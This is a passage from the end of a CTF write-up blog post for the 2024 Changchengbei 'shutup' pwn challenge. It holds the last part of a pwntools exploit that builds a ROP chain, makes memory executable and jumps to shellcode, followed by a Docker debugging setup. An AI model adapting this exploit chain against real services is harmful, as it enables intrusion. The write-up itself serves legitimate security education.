rop_chain.extend(make_bytes(base + 0x40, flat(    [        pop_rbx_rbp_r12_r13_r14_r15, 0, 0, base + 0x40 + 8 * 8, 7, 0, 0,        0x4007C0, # mov     rdx, r13        pop_rbp, 0x0601060,        pop_rdi, 2,        get_rax,        pop_rdi, base & (~0xfff),        pop_rsi_r15, 0x1000, 0,        0x000000000040094b, # jmp ptr[rbp]        base + 0xe0,        shellcode    ], filler=b"\x00")))
rop_chain.extend(make_bytes(0x00601068, b"7"))rop_chain.extend(make_bytes(0x00601070, p8(0xa)))
io.sendline(flat({    0: b"0\x00",    0x10: base,    0x18: rop_chain + [        pop_rdi, 2**32-((0x000601060-0x600fd8)//8), # read got        get_rax,        0x0000400715,    ]}))
io.shutdown("send")
io.interactive()
```

![image-20240401045219256](./images/15.webp)

For a different libc, just modify the `offset` variable above.

## Appendix

Below is the Docker debugging environment for Ubuntu GLIBC 2.35-0ubuntu3.1.

Dockerfile

```dockerfile
FROM ubuntu:22.04@sha256:b492494d8e0113c4ad3fe4528a4b5ff89faa5331f7d52c5c138196f69ce176a6
RUN apt updateRUN apt install socat -yyq
RUN useradd -M -s /bin/false ctf
WORKDIR /appCOPY your_elf flag /app/RUN chmod +x /app/your_elf && chmod -w /app/your_elf && chmod -w /app/flag
USER ctf
CMD ["socat", "TCP-LISTEN:9999,reuseaddr,fork", "EXEC:/app/your_elf"]
```

docker-compose.yml

```yaml
version: '3'services:  pwn-dev:    build: .    ports:      - "9999:9999"    privileged: true    restart: unless-stopped
```

Challenge zip

[Csome/CTFTask/2024-03_长城杯](https://gitee.com/csomebro/ctftask/tree/master/2024-03_%E9%95%BF%E5%9F%8E%E6%9D%AF)

[2024长城杯初赛] Pwn题SomeHash SomeTime shutup题解

<https://blog.csome.cc/p/2024changchengbei/>

作者

Csome

发布于

2024-03-31

许可协议

[CC BY-SA 3.0](https://creativecommons.org/licenses/by-sa/3.0/)

[[9th XCTF Final AwD Pwn] 出题心得](/p/xctf-adpwnwp/) [House of Some 2 —— 高版本Glibc的IO_FILE利用思路](/p/house-of-some-2/)

© 2026 Csome. All Rights Reserved. /
[RSS](/rss.xml) /
[Sitemap](/sitemap-index.xml)
Powered by
[Astro](https://astro.build) &
[Fuwari](https://github.com/saicaca/fuwari)
